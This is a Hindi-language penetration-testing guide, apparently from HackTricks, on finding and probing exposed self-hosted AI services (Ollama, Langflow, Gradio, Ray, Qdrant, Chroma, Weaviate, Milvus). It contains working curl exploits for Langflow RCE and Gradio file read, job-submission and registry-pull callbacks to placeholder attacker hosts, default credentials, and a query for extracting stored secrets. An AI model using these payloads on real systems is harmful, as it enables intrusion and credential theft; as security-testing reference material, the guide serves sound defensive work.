# <span class="translation-source-anchor" id="exposed-self-hosted-ai-services"></span>उजागर स्व-होस्टेड AI सेवाएँ

{{#include ../banners/hacktricks-training.md}}

AI सुविधाएँ बनाने वाली टीमें अक्सर अपने मॉडल रनर, एजेंट बिल्डर, डेमो UI, कंप्यूट क्लस्टर और वेक्टर डेटाबेस चलाती हैं। इनमें से कई टूल लैपटॉप या बंद लैब नेटवर्क के लिए बनाए गए थे, इसलिए इनमें **डिफ़ॉल्ट रूप से कोई प्रमाणीकरण नहीं होता** या ये प्रमाणीकरण की कोई आसान तरकीब सक्षम करके आते हैं। जब ऐसी कोई सेवा हमलावर के लिए पहुँच योग्य होती है, तो आम तौर पर इसका प्रभाव इनमें से किसी एक समूह में आता है:

- GPU और मॉडल का मुफ़्त इस्तेमाल, और निजी मॉडलों की चोरी।
- प्रॉम्प्ट, दस्तावेज़ों और एम्बेडिंग्स का लीक होना।
- प्रोसेस एनवायरनमेंट से गोपनीय जानकारी लीक होना (LLM प्रदाता की कुंजियाँ, क्लाउड क्रेडेंशियल)।
- कोड निष्पादन, क्योंकि इनमें से कुछ API **एक सुविधा के रूप में** कोड चलाते हैं।

यह पृष्ठ बताता है कि इन सेवाओं को कैसे ढूँढ़ें और हर प्रकार के API पर क्या जाँचना है। स्वयं होस्ट किए गए इन्फ़रेंस सर्वर को सुदृढ़ बनाने और llama.cpp के `/slots` लीक के बारे में जानने के लिए, [स्वयं होस्ट किए गए LLM इन्फ़रेंस को सुदृढ़ बनाना](AI-Self-Hosted-LLM-Inference-Hardening.md#prompt-leakage-via-debug-and-monitoring-endpoints) देखें। दुर्भावनापूर्ण मॉडल फ़ाइलों के लिए, [AI Models RCE](AI-Models-RCE.md) देखें।

## <span class="translation-source-anchor" id="fingerprinting"></span>फ़िंगरप्रिंटिंग

इन अनुरोधों को बिना क्रेडेंशियल के भेजें। अपेक्षित फ़ील्ड वाला JSON उत्तर उत्पाद और अक्सर उसका संस्करण पहचान देता है, जिससे पता चलता है कि नीचे दी गई कौन-सी जाँचें लागू होती हैं। पोर्ट दस्तावेज़ों में दिए गए डिफ़ॉल्ट पोर्ट हैं या आधिकारिक रन के लिए उपयोग किए जाने वाले पोर्ट हैं उदाहरणों में।<sup>[[1]](#references)[[2]](#references)[[3]](#references)[[4]](#references)[[5]](#references)[[6]](#references)[[7]](#references)[[8]](#references)[[9]](#references)[[10]](#references)[[11]](#references)[[12]](#references)[[13]](#references)[[14]](#references)</sup>

| उत्पाद | आम पोर्ट | बिना प्रमाणीकरण का अनुरोध | इसकी पहचान कैसे करें |
| --- | --- | --- | --- |
| Ollama | 11434 | `GET /api/version`, `GET /api/tags` | संस्करण JSON, स्थानीय मॉडलों की सूची |
| Langflow | 7860 | `GET /api/v1/version` | Langflow संस्करण JSON |
| Gradio | 7860 | `GET /config` | Gradio संस्करण और घटक ID वाला ऐप कॉन्फ़िगरेशन |
| Ray डैशबोर्ड | 8265 | `GET /api/version`, `GET /api/jobs/` | `ray_version`, सबमिट की गई जॉब की सूची |
| क्रोमा | 8000 | `GET /api/v2/heartbeat`, `GET /api/v2/version` | हार्टबीट मान, Chroma संस्करण |
| क्वाड्रेंट | 6333 | `GET /`, `GET /collections` | Qdrant संस्करण, कलेक्शन की सूची |
| वीविएट | - | `GET /v1/meta`, `GET /v1/schema` | Weaviate संस्करण, क्लास की सूची |
| मिल्वस | 19530 | `POST /v2/vectordb/collections/list` | कलेक्शन की सूची, या प्रमाणीकरण त्रुटि |

ये सेवाएँ अक्सर किसी पथ उपसर्ग के अंतर्गत रिवर्स प्रॉक्सी के पीछे भी प्रकाशित होती हैं (उदाहरण के लिए `/ollama/` या `/ray/`), इसलिए JavaScript बंडलों या API दस्तावेज़ों में मिले किसी भी उपसर्ग के साथ अनुरोध दोहराएँ।

## <span class="translation-source-anchor" id="unauthenticated-inference-and-model-management-apis"></span>बिना प्रमाणीकरण वाले इन्फ़रेंस और मॉडल-प्रबंधन API

मॉडल रनर आमतौर पर एक ही REST API उपलब्ध कराते हैं, जिसमें इन्फ़रेंस रूट और प्रशासनिक रूट दोनों शामिल होते हैं। Ollama इसका एक अच्छा उदाहरण है। इसमें अंतर्निहित प्रमाणीकरण नहीं है और यह डिफ़ॉल्ट रूप से `127.0.0.1:11434` से बाइंड होता है, जबकि `OLLAMA_HOST` बाइंड पता बदलता है।<sup>[[1]](#references)[[15]](#references)</sup> आधिकारिक Docker इमेज कंटेनर के भीतर `OLLAMA_HOST=0.0.0.0:11434` सेट करती है, `EXPOSE 11434` घोषित करती है और उसमें `USER` निर्देश नहीं है, इसलिए सर्वर कंटेनर में root के रूप में चलता है।<sup>[[16]](#references)</sup> `EXPOSE` पोर्ट को होस्ट पर प्रकाशित नहीं करता, इसलिए होस्ट से पहुँच उपलब्ध होना डिप्लॉयमेंट पर निर्भर करता है। दस्तावेज़ीकृत `docker run` कमांड `-p 11434:11434` का उपयोग करते हैं, और Docker ऐसा मैपिंग होस्ट के सभी इंटरफ़ेस पर प्रकाशित करता है, जब तक कि होस्ट IP न दिया गया हो।<sup>[[17]](#references)[[18]](#references)</sup>

रूट के प्रत्येक समूह से हमलावर को क्या मिलता है:<sup>[[2]](#references)</sup>

| रूट | बिना प्रमाणीकरण के प्रभाव |
| --- | --- |
| `GET /api/tags`, `GET /api/ps` | स्थानीय और लोड किए गए मॉडलों की सूची, जिसमें निजी कस्टम मॉडल भी शामिल हैं |
| `POST /api/show` | मॉडल का विवरण, जिसमें Modelfile, टेम्पलेट और **सिस्टम प्रॉम्प्ट** शामिल हैं |
| `POST /api/generate`, `/api/chat`, `/api/embed` | पीड़ित के हार्डवेयर पर मुफ़्त इन्फ़रेंस |
| `POST /api/pull`, `/api/push` | सर्वर से हमलावर द्वारा चुनी गई रजिस्ट्री से मॉडल डाउनलोड करवाना या वहाँ मॉडल अपलोड करवाना |
| `POST /api/create`, `/api/copy`, `DELETE /api/delete` | मॉडल बनाना, ओवरराइट करना या हटाना |

```bash
curl -s http://target:11434/api/tags
curl -s http://target:11434/api/show -d '{"model":"<name from /api/tags>"}'
# Outbound fetch to a registry you control: only look for the callback
curl -s http://target:11434/api/pull -d '{"model":"<your-host>/library/test:latest","insecure":true}'
```

बिना क्रेडेंशियल के मिली मॉडल सूची ही जोखिम में पड़े होने का प्रमाण है। कस्टम मॉडल में अक्सर `/api/show` में एक आंतरिक सिस्टम प्रॉम्प्ट होता है। आपके होस्ट की ओर पुल करना साबित करता है कि सर्वर हमलावर द्वारा चुनी गई रजिस्ट्रियों से मेनिफ़ेस्ट फ़ेच करता है। आपकी रजिस्ट्री की ओर `/api/push` करने से यह जोखिम मॉडल की चोरी में बदल जाता है। वास्तविक लक्ष्यों पर create या delete रूट न चलाएँ।

रजिस्ट्री पुल पार्सर पर हमले की सतह भी हैं, क्योंकि सर्वर रिमोट मेनिफ़ेस्ट के मानों का इस्तेमाल करके ब्लॉब संग्रहीत करता है। Probllama (CVE-2024-37032, Ollama 0.1.34 में ठीक किया गया) में, मेनिफ़ेस्ट के `digest` को बिना जाँच के फ़ाइल नाम के रूप में इस्तेमाल किया गया था। इसलिए, एक दुर्भावनापूर्ण रजिस्ट्री `../` अनुक्रमों के ज़रिए blobs डायरेक्टरी के बाहर फ़ाइलें लिख सकती थी। ऐसा मनगढ़ंत मेनिफ़ेस्ट पुश करने पर, जिसका digest किसी स्थानीय फ़ाइल की ओर संकेत करता था, वह फ़ाइल हमलावर की रजिस्ट्री तक लीक हो गई। Wiz ने Docker में RCE हासिल किया, जहाँ सर्वर root के रूप में चलता है। इसके लिए एक साझा लाइब्रेरी लिखकर उसे `/etc/ld.so.preload` में जोड़ा गया, फिर `/api/chat` को कॉल किया गया, ताकि एक नई प्रक्रिया उसे लोड करे।<sup>[[15]](#references)</sup> जब कोई रनर मनमानी रजिस्ट्रियों से पुल कर सकता है, तो जाँचें कि वह मेनिफ़ेस्ट फ़ील्ड को पाथ में कैसे बदलता है।

## <span class="translation-source-anchor" id="apis-that-execute-code-by-design"></span>ऐसे API जो डिज़ाइन के अनुसार कोड चलाते हैं

संबंधित: [Flowise में प्रति-अनुरोध वर्कफ़्लो-कोड ओवरराइड](../pentesting-web/server-side-javascript-injection.md#per-request-workflow-code-overrides-flowise)।

### <span class="translation-source-anchor" id="job-submission-apis"></span>जॉब सबमिशन API

वितरित कंप्यूट फ़्रेमवर्क कोड निष्पादन को अपनी मुख्य सुविधा मानते हैं। डैशबोर्ड पोर्ट (8265) पर Ray Jobs API, `entrypoint` शेल कमांड स्वीकार करता है और उसे क्लस्टर पर चलाता है।<sup>[[19]](#references)</sup> Oligo ShadowRay शोध के अनुसार Jobs API में कोई प्राधिकरण नहीं है और डैशबोर्ड `0.0.0.0` से बाइंड होता है। संबंधित CVE-2023-48022 विवादित है, क्योंकि Ray को केवल नियंत्रित नेटवर्क के भीतर चलाने की अपेक्षा है।<sup>[[20]](#references)</sup> Ray ने 2.52.0 में वैकल्पिक टोकन प्रमाणीकरण (`RAY_AUTH_MODE=token`) जोड़ा। Ray 2.59 में `ray.init()` से शुरू किए गए स्थानीय क्लस्टरों के लिए यह डिफ़ॉल्ट रूप से सक्षम है; उपलब्ध टोकन के बिना `ray start --head` अब भी बिना प्रमाणीकरण के शुरू हो सकता है। Ray, 2.61 के लिए डिफ़ॉल्ट प्रमाणीकरण को व्यापक रूप से लागू करने की योजना बताता है, इसलिए यह मानने के बजाय कि डैशबोर्ड खुला है, तैनात संस्करण और लॉन्च मोड की जाँच करें।<sup>[[21]](#references)</sup>

```bash
curl -s http://target:8265/api/version
curl -s http://target:8265/api/jobs/   # existing entrypoints often contain secrets
# Only if the scope allows code execution: DNS callback as proof
curl -s -X POST http://target:8265/api/jobs/ -H 'Content-Type: application/json' \
  -d '{"entrypoint":"nslookup <oast-host>","runtime_env":{}}'
```

इस तरह के डैशबोर्ड में पुराने संस्करणों पर जाँचने लायक सहायक रूट भी होते हैं। Ray 2.8.1 से पहले, `/log_proxy?url=` किसी भी HTTP(S) URL को फ़ेच करता था (क्लाउड मेटाडेटा तक SSRF) और `/api/v0/logs/file` मनमाना `filename` पाथ स्वीकार करता था—दोनों बिना प्रमाणीकरण के।<sup>[[8]](#references)</sup>

### <span class="translation-source-anchor" id="code-validation-endpoints-that-run-function-definitions"></span>ऐसे कोड “वैलिडेशन” एंडपॉइंट जो फ़ंक्शन परिभाषाएँ चलाते हैं

कस्टम Python घटक स्वीकार करने वाले एजेंट बिल्डर कभी-कभी कोड को `ast` से पार्स करके और केवल फ़ंक्शन परिभाषाओं को `exec()` के साथ चलाकर उसे “वैलिडेट” करते हैं। यह सुरक्षित नहीं है। Python **फ़ंक्शन परिभाषित करते समय डेकोरेटर और डिफ़ॉल्ट आर्ग्युमेंट मानों का मूल्यांकन करता है**, इसलिए वहाँ रखा गया कोड तब भी चलता है, जब फ़ंक्शन का बॉडी कभी न चले। Langflow का `POST /api/v1/validate/code` इसी तरह काम करता था और 1.3.0 से पहले बिना प्रमाणीकरण के उपलब्ध था (CVE-2025-3248)। कमांड का आउटपुट शामिल करने वाला अपवाद उठाने पर एंडपॉइंट प्रतिक्रिया में वह आउटपुट लौटा देता है:<sup>[[22]](#references)</sup>

```bash
# Decorator variant
curl -s -X POST -H 'Content-Type: application/json' http://target:7860/api/v1/validate/code \
  -d '{"code": "@exec(\"raise Exception(__import__(\\\"subprocess\\\").check_output(\\\"id\\\"))\")\ndef foo():\n  pass"}'
# Default-argument variant
curl -s -X POST -H 'Content-Type: application/json' http://target:7860/api/v1/validate/code \
  -d '{"code":"def foo(cmd=exec(\"raise Exception(__import__(\\\"subprocess\\\").check_output(\\\"id\\\"))\")):\n  pass"}'
```

ऐसे पैटर्न के लिए किसी भी ऐसे एंडपॉइंट की जाँच करें जो उपयोगकर्ता के कोड को कंपाइल, लिंट या “चेक” करता हो, और प्रमाण के तौर पर DNS कॉलबैक को प्राथमिकता दें।

#### <span class="translation-source-anchor" id="recover-encrypted-langflow-variables"></span>एन्क्रिप्ट किए गए Langflow वेरिएबल पुनर्प्राप्त करें

Langflow प्रक्रिया में कोड निष्पादन प्राप्त करने के बाद, उसका डेटाबेस और इंस्टेंस सीक्रेट `LANGFLOW_SECRET_KEY` में या जनरेट की गई `secret_key` फ़ाइल में ढूँढ़ें।<sup>[[34]](#references)[[37]](#references)</sup> यह फ़ाइल एक रिपोर्ट किए गए कंटेनर में `/app/data/.cache/langflow/secret_key` पर मिली थी, लेकिन दोनों पाथ डिप्लॉयमेंट पर निर्भर करते हैं।<sup>[[34]](#references)</sup> Langflow अपनी `variable` तालिका में `Credential`-टाइप की पंक्तियों को Fernet से एन्क्रिप्ट करता है।<sup>[[34]](#references)[[36]](#references)</sup> इन पंक्तियों को क्वेरी करें और हर संग्रहीत सीक्रेट के स्वामी की पहचान करने के लिए `user_id` का उपयोग करें।<sup>[[37]](#references)</sup>

```sql
SELECT name, user_id, value FROM variable WHERE type = 'Credential';
```

इंस्टेंस सीक्रेट सीधे Fernet को देने के बजाय, इंस्टॉल किए गए Langflow रिलीज़ के डिक्रिप्शन हेल्पर का उपयोग करें।<sup>[[34]](#references)[[35]](#references)</sup> 1.10.0 तक, छोटे सीक्रेट (32 वर्णों से कम) सीड किए गए Python `random` के ज़रिए Fernet कुंजी बनाते थे। 1.10.1 से, नया एन्क्रिप्शन SHA-256 से कुंजी बनाता है, जबकि `get_fernet_for_decryption()` लेगेसी कुंजी के फ़ॉलबैक के साथ पुराने साइफ़रटेक्स्ट को अब भी पढ़ सकता है।<sup>[[34]](#references)[[35]](#references)</sup> लंबे सीक्रेट एक अलग base64-पैडिंग शाखा का उपयोग करते हैं, इसलिए सही कुंजी-निर्माण, कुंजी की लंबाई और रिलीज़—दोनों पर निर्भर करता है।<sup>[[34]](#references)[[35]](#references)</sup> उसी कंटेनर से आगे पहुँच के लिए, [रनटाइम सॉकेट एक्सपोज़र](../linux-hardening/containers-namespaces/container-security/runtime-api-and-daemon-exposure.md) और [क्लाउड इंस्टेंस मेटाडेटा](../linux-hardening/post-exploitation/cloud-instance-metadata.md) देखें।

### <span class="translation-source-anchor" id="auto-login-and-default-superuser-token-routes"></span>ऑटो-लॉगिन और डिफ़ॉल्ट सुपरयूज़र टोकन रूट

एकल-उपयोगकर्ता वाले टूल अक्सर ऐसा शॉर्टकट देते हैं, जो हर आगंतुक को एडमिनिस्ट्रेटर के रूप में लॉग इन कर देता है। Langflow में, जब `AUTO_LOGIN` सक्षम होता है, तो `GET /api/v1/auto_login` किसी भी कॉलर को डिफ़ॉल्ट सुपरयूज़र के टोकन देता है। अक्षम होने पर, रूट `Auto login is disabled.` का जवाब देता है।<sup>[[23]](#references)</sup> Langflow OSS 1.0.0 से 1.10.0 तक यह डिफ़ॉल्ट रूप से सक्षम था (CVE-2026-9103)। ऊपर दिए गए प्रमाणित कोड-सत्यापन रूट के साथ इसे जोड़ने पर बिना प्रमाणीकरण के RCE फिर संभव हो जाता है (CVE-2026-9198, जिसकी रिपोर्ट Harish Kolla ने की थी)।<sup>[[24]](#references)[[25]](#references)[[33]](#references)</sup> मौजूदा आधिकारिक रिलीज़ पैकेज और Docker इमेज ऑटोमैटिक लॉगिन को अक्षम करते हैं और सुपरयूज़र पासवर्ड की आवश्यकता रखते हैं, लेकिन डेवलपमेंट ब्रांच में यह अब भी चालू है।<sup>[[3]](#references)</sup>

```bash
TOKEN=$(curl -s http://target:7860/api/v1/auto_login | jq -r .access_token)
curl -s -H "Authorization: Bearer $TOKEN" http://target:7860/api/v1/users/whoami
```

कोड निष्पादन के बिना भी, सुपरयूज़र टोकन से हर फ़्लो और संग्रहीत प्रोवाइडर क्रेडेंशियल तक पहुँच मिलती है। स्वचालित परीक्षण में इससे जुड़ी पूर्वापेक्षा जाँच के लिए, [वेब ब्लैक-बॉक्स AI पेंटेस्टर बॉट्स](Web-Black-Box-AI-Pentester-Bots.md) देखें।

## <span class="translation-source-anchor" id="file-serving-and-rpc-routes-in-ml-demo-uis"></span>ML डेमो UI में फ़ाइल-सर्विंग और RPC रूट

ML डेमो फ़्रेमवर्क सामान्य रूट के ज़रिए अपलोड की गई और जनरेट की गई फ़ाइलें सर्व करते हैं और फ़्रंटएंड को सर्वर-साइड कंपोनेंट हेल्पर कॉल करने देते हैं। Gradio इसके लिए `/config`, `/upload` और `/file=<path>` उपलब्ध कराता है।<sup>[[5]](#references)</sup> किसी भी समान फ़्रेमवर्क में इन दो तरीकों की जाँच करना उचित है:

- **अपलोड की सबडायरेक्टरी से पाथ ट्रैवर्सल:** अगर फ़ाइल रूट केवल यह जाँचता है कि पाथ टेम्प फ़ोल्डर के भीतर शुरू होता है, तो सबडायरेक्टरी बनाने के लिए एक फ़ाइल अपलोड करें, फिर `../` या `%2e%2e%2f` से उससे बाहर निकलें। Gradio 4.0 से 4.10 तक (CVE-2023-51449) इस तरह असुरक्षित था।<sup>[[26]](#references)[[27]](#references)</sup> क्लाइंट को पाथ सामान्य करने से रोकने के लिए अनुरोध `curl --path-as-is` के साथ भेजें।
- **मनमाने मेथड का डिस्पैच:** उपयोगकर्ता के इनपुट के साथ `getattr(component, fn_name)` कॉल करने वाला एंडपॉइंट हमलावर को आंतरिक हेल्पर कॉल करने देता है। 4.13.0 से पहले, Gradio का `/component_server` ऐसा करता था। 4.3 से 4.12 तक, `move_resource_to_block_cache` किसी भी स्थानीय फ़ाइल को कैश में कॉपी कर देता था, जहाँ से `/file=` उसे डाउनलोड कर सकता था। 3.47 से 3.50.2 तक, दूसरे हेल्पर फ़ाइल पढ़ने और पूर्ण-रीड SSRF की सुविधा देते थे।<sup>[[26]](#references)[[28]](#references)</sup> संशोधित सर्वर उन हेल्पर के लिए `Function not found.` जवाब देता है, जिन्हें सर्वर फ़ंक्शन के रूप में चिह्नित नहीं किया गया है।<sup>[[28]](#references)</sup>

```bash
curl -s http://target:7860/config | jq '.components[].id'
curl -s http://target:7860/component_server -H 'Content-Type: application/json' \
  -d '{"component_id":"1","data":"/etc/hostname","fn_name":"move_resource_to_block_cache","session_hash":"aaa"}'
curl -s 'http://target:7860/file=<returned_path>'
```

Hugging Face Spaces पर Space के सीक्रेट पर्यावरण वेरिएबल होते हैं, इसलिए `/proc/self/environ` सबसे मूल्यवान फ़ाइल है। Horizon3 ने इसे HTTP `Range` हेडर के साथ पढ़ा।<sup>[[26]](#references)</sup>

## <span class="translation-source-anchor" id="vector-databases-used-by-rag"></span>RAG में इस्तेमाल होने वाले वेक्टर डेटाबेस

RAG मूल दस्तावेज़ों के खंड, उनके एम्बेडिंग और मेटाडेटा को वेक्टर डेटाबेस में संग्रहीत करता है, और असिस्टेंट सबसे प्रासंगिक परिणामों को अपने प्रॉम्प्ट में रखता है। इसलिए पढ़ने की पहुँच से **निजी दस्तावेज़ों का सादा टेक्स्ट** लीक हो जाता है। लिखने की पहुँच हमलावर को ऐसे खंड जोड़ने देती है जिन्हें बाद में अन्य उपयोगकर्ताओं के प्रॉम्प्ट में पुनः प्राप्त किया जाता है; यह स्थायी अप्रत्यक्ष प्रॉम्प्ट इंजेक्शन है (देखें [AI प्रॉम्प्ट](AI-Prompts.md#third-party-or-indirect-prompt-injection))।

स्वयं-होस्ट किए गए वेक्टर डेटाबेस के लिए जाँचें कि प्रमाणीकरण कॉन्फ़िगर किया गया है या अनाम पहुँच सक्षम है:

- **Qdrant**: स्वयं तैनात इंस्टेंस सभी इंटरफ़ेस पर बिना प्रमाणीकरण के सुनते हैं। कॉन्फ़िगर होने पर, कुंजी `api-key` हेडर में या `Authorization: Bearer` के रूप में जाती है। केवल-पढ़ने की और प्रति-कलेक्शन कुंजियाँ भी हो सकती हैं।<sup>[[11]](#references)</sup>
- **Chroma**: प्रमाणीकरण डिफ़ॉल्ट रूप से अक्षम होता है। टोकन प्रमाणीकरण में `Authorization` या `X-Chroma-Token` का उपयोग होता है।<sup>[[29]](#references)</sup>
- **Weaviate**: अनाम पहुँच सक्षम होने पर, बिना क्रेडेंशियल वाले अनुरोध `user: anonymous` के रूप में प्रमाणित होते हैं और उस उपयोगकर्ता की उपलब्ध अनुमतियाँ प्राप्त करते हैं।<sup>[[30]](#references)</sup>
- **Milvus**: प्रमाणीकरण तब तक बंद रहता है, जब तक `common.security.authorizationEnabled` का मान `true` न हो। चालू होने पर, डिफ़ॉल्ट `root` उपयोगकर्ता का पासवर्ड `Milvus` होता है और टोकन का प्रारूप `username:password` होता है।<sup>[[31]](#references)[[14]](#references)</sup>

निजी डेटा वाला ऐसा रिस्पॉन्स, जिसे देखने के लिए क्रेडेंशियल की ज़रूरत न हो, डेटा के उजागर होने का संकेत है। जहाँ प्रमाणीकरण सक्षम हो, वहाँ किसी भी अपरिवर्तित डिफ़ॉल्ट खाते का अलग से आकलन करें:<sup>[[12]](#references)[[10]](#references)[[13]](#references)[[14]](#references)</sup>

```bash
curl -s http://target:6333/collections
curl -s -X POST http://target:6333/collections/<name>/points/scroll -H 'Content-Type: application/json' -d '{"limit":3,"with_payload":true}'
curl -s http://target:8000/api/v2/tenants/default_tenant/databases/default_database/collections
curl -s 'http://target:<weaviate-port>/v1/objects?limit=3'
curl -s -X POST http://target:19530/v2/vectordb/collections/list -H 'Authorization: Bearer root:Milvus' -H 'Content-Type: application/json' -d '{}'
```

जाँचें कि पेलोड में दस्तावेज़ का टेक्स्ट, उपयोगकर्ता पहचानकर्ता या टेनेंट के नाम तो नहीं हैं। प्रोडक्शन डेटा को दूषित किए बिना लिखने की पहुँच दिखाने के लिए, एक खाली और स्पष्ट नाम वाला कलेक्शन बनाएँ और उसे तुरंत मिटा दें—और ऐसा तभी करें जब दायरा इसकी अनुमति देता हो।

इन सर्वरों पर प्रमाणीकरण भी बहुत देर से हो सकता है। Chroma के Python FastAPI सर्वर (1.0.0 से कम-से-कम 1.5.8 तक, CVE-2026-45829) में, कलेक्शन बनाने वाले रूट ने प्रमाणीकरण जाँच से पहले क्लाइंट द्वारा दिया गया एम्बेडिंग फ़ंक्शन तैयार किया। ऐसा कॉन्फ़िगरेशन जिसमें हमलावर के नियंत्रण वाले Hugging Face मॉडल का संदर्भ `trust_remote_code: true` के साथ दिया गया था, अनुरोध अस्वीकार किए जाने पर भी हमलावर का कोड चला देता था। Rust फ़्रंटएंड प्रभावित नहीं था।<sup>[[32]](#references)</sup> जब किसी अनुरोध में मॉडल या प्लगइन कॉन्फ़िगरेशन हो, तो बिना क्रेडेंशियल के उसका परीक्षण करें और देखें कि आपके मॉडल रिपॉज़िटरी पर कोई आउटबाउंड फ़ेच होता है या नहीं।

## <span class="translation-source-anchor" id="references"></span>संदर्भ

- [1] [Ollama के अक्सर पूछे जाने वाले सवाल](https://github.com/ollama/ollama/blob/main/docs/faq.mdx)
- [2] [Ollama API दस्तावेज़](https://github.com/ollama/ollama/blob/main/docs/api.md)
- [3] [Langflow README](https://github.com/langflow-ai/langflow/blob/main/README.md)
- [4] [Langflow स्रोत - API v1 एंडपॉइंट](https://github.com/langflow-ai/langflow/blob/main/src/backend/base/langflow/api/v1/endpoints.py)
- [5] [Gradio स्रोत - routes.py](https://github.com/gradio-app/gradio/blob/main/gradio/routes.py)
- [6] [Gradio स्रोत - http_server.py](https://github.com/gradio-app/gradio/blob/main/gradio/http_server.py)
- [7] [Ray स्रोत - job_head.py](https://github.com/ray-project/ray/blob/master/python/ray/dashboard/modules/job/job_head.py)
- [8] [Bishop Fox - Ray, संस्करण 2.6.3, 2.8.0](https://bishopfox.com/blog/ray-versions-2-6-3-2-8-0)
- [9] [Chroma स्रोत - Python क्लाइंट डिफ़ॉल्ट](https://github.com/chroma-core/chroma/blob/main/chromadb/__init__.py)
- [10] [Chroma स्रोत - FastAPI सर्वर रूट](https://github.com/chroma-core/chroma/blob/main/chromadb/server/fastapi/__init__.py)
- [11] [Qdrant - सुरक्षा](https://qdrant.tech/documentation/security/)
- [12] [Qdrant OpenAPI विनिर्देश](https://github.com/qdrant/qdrant/blob/master/docs/redoc/master/openapi.json)
- [13] [Weaviate OpenAPI विनिर्देश](https://github.com/weaviate/weaviate/blob/main/openapi-specs/schema.json)
- [14] [Milvus - Milvus सर्वर से कनेक्ट करें](https://milvus.io/docs/connect-to-milvus-server.md)
- [15] [Wiz - Probllama: Ollama रिमोट कोड निष्पादन भेद्यता (CVE-2024-37032)](https://www.wiz.io/blog/probllama-ollama-vulnerability-cve-2024-37032)
- [16] [Ollama Dockerfile](https://github.com/ollama/ollama/blob/main/Dockerfile)
- [17] [Ollama Docker दस्तावेज़](https://github.com/ollama/ollama/blob/main/docs/docker.mdx)
- [18] [Docker - Publishing and exposing ports](https://docs.docker.com/get-started/docker-concepts/running-containers/publishing-ports/)
- [19] [Ray जॉब्स REST API](https://docs.ray.io/en/latest/cluster/running-applications/job-submission/rest.html)
- [20] [Oligo - ShadowRay: AI वर्कलोड को निशाना बनाने वाला पहला ज्ञात हमला अभियान, जिसका वास्तविक दुनिया में दुरुपयोग हुआ](https://www.oligo.security/blog/shadowray-attack-ai-workloads-actively-exploited-in-the-wild)
- [21] [Ray टोकन प्रमाणीकरण](https://docs.ray.io/en/latest/ray-security/token-auth.html)
- [22] [Horizon3.ai - किसी भी गति पर असुरक्षित: Langflow AI में अनधिकृत RCE के लिए Python Exec का दुरुपयोग](https://horizon3.ai/attack-research/disclosures/unsafe-at-any-speed-abusing-python-exec-for-unauth-rce-in-langflow-ai/)
- [23] [Langflow स्रोत - लॉगिन राउटर](https://github.com/langflow-ai/langflow/blob/main/src/backend/base/langflow/api/v1/login.py)
- [24] [NVD - CVE-2026-9103](https://nvd.nist.gov/vuln/detail/CVE-2026-9103)
- [25] [NVD - CVE-2026-9198](https://nvd.nist.gov/vuln/detail/CVE-2026-9198)
- [26] [Horizon3.ai - Gradio में फ़ाइल पढ़ने की कमजोरियों का फायदा उठाकर Hugging Face Spaces से गोपनीय जानकारी चुराना](https://horizon3.ai/attack-research/disclosures/exploiting-file-read-vulnerabilities-in-gradio-to-steal-secrets-from-hugging-face-spaces/)
- [27] [Gradio सुरक्षा सलाह GHSA-6qm2-wpxq-7qh2](https://github.com/gradio-app/gradio/security/advisories/GHSA-6qm2-wpxq-7qh2)
- [28] [`/component_server` के लिए Gradio सुधार कमिट](https://github.com/gradio-app/gradio/commit/24a583688046867ca8b8b02959c441818bdb34a2)
- [29] [Chroma Cookbook - Chroma-मूल प्रमाणीकरण](https://cookbook.chromadb.dev/security/legacy-auth/)
- [30] [Weaviate - प्रमाणीकरण](https://docs.weaviate.io/weaviate/configuration/authentication)
- [31] [Milvus - उपयोगकर्ता पहुँच प्रमाणित करें](https://milvus.io/docs/authenticate.md)
- [32] [HiddenLayer - ChromaToast, प्रमाणीकरण से पहले उपलब्ध](https://www.hiddenlayer.com/research/chromatoast-served-pre-auth)
- [33] [IBM सुरक्षा बुलेटिन - ऑटो-लॉगिन बायपास और कोड सत्यापन के ज़रिए अनधिकृत रिमोट कोड निष्पादन (CVE-2026-9198)](https://www.ibm.com/support/pages/node/7278927)
- [34] [Langflow परामर्श — कमज़ोर Fernet कुंजी व्युत्पत्ति और क्रेडेंशियल पुनर्प्राप्ति](https://github.com/langflow-ai/langflow/security/advisories/GHSA-jxw3-mjmx-3pqm)
- [35] [Langflow प्रमाणीकरण कुंजी व्युत्पत्ति और डिक्रिप्शन स्रोत](https://github.com/langflow-ai/langflow/blob/main/src/backend/base/langflow/services/auth/utils.py)
- [36] [Langflow वैरिएबल स्टोरेज स्रोत](https://github.com/langflow-ai/langflow/blob/main/src/backend/base/langflow/services/variable/service.py)
- [37] [VulnCheck — वही हमलावर, दूसरा दरवाज़ा](https://www.vulncheck.com/blog/microsoft-secret-hunter)
